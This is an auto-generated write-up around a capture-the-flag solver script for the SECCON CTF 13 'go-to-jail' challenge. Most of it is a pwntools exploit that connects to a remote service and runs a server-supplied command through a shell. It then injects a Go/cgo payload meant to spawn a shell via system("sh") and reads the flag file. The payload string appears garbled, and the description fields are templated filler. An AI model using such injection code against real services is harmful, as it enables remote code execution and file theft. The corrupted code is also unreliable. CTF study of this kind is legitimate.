# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-720F286C0B3A10D1`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202411_SECCON_CTF_13_Quals/jail/go-to-jail/solver/exploit.py
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202411_SECCON_CTF_13_Quals/jail/go-to-jail/solver/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

include"main.go" define/**/func main(//\\ PoW Exploit

## Concept

include"main.go" define/**/func main(//\\ PoW Exploit

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

include"main.go" define/**/func main(//\\ PoW Exploit

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
import pwn
import os
import subprocess
import time

pwn.context.log_level = "debug"

code = """
//\\
package main
/*#define main
#include"main.go"
__attribute__ func func constructor))f func)<%system func"sh");}*///\\
import "C"//\\
/*
#define/**/func main(//\\
){}
""".strip()
print(f"len: {len(code)}")  # 165

io = pwn.remote(
    os.getenv("SECCON_HOST", "localhost"),
    os.getenv("SECCON_PORT", "5000"),
)

# PoW
pow_cmd = io.recvuntil(b"solution: ").decode().splitlines()[1]
io.sendline(subprocess.run(pow_cmd, shell=True, capture_output=True).stdout)

# Exploit
io.recvuntil(b":")
for line in code.splitlines():
    io.sendline(line.encode())
io.sendline(b"__EOF__")
time.sleep(1)

io.sendline(b"cat /flag-*.txt")
io.sendline(b"exit")

print(io.recvuntil(b"Executed").decode().strip())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202411_SECCON_CTF_13_Quals/jail/go-to-jail/solver/exploit.py`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202411_SECCON_CTF_13_Quals/jail/go-to-jail/solver/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
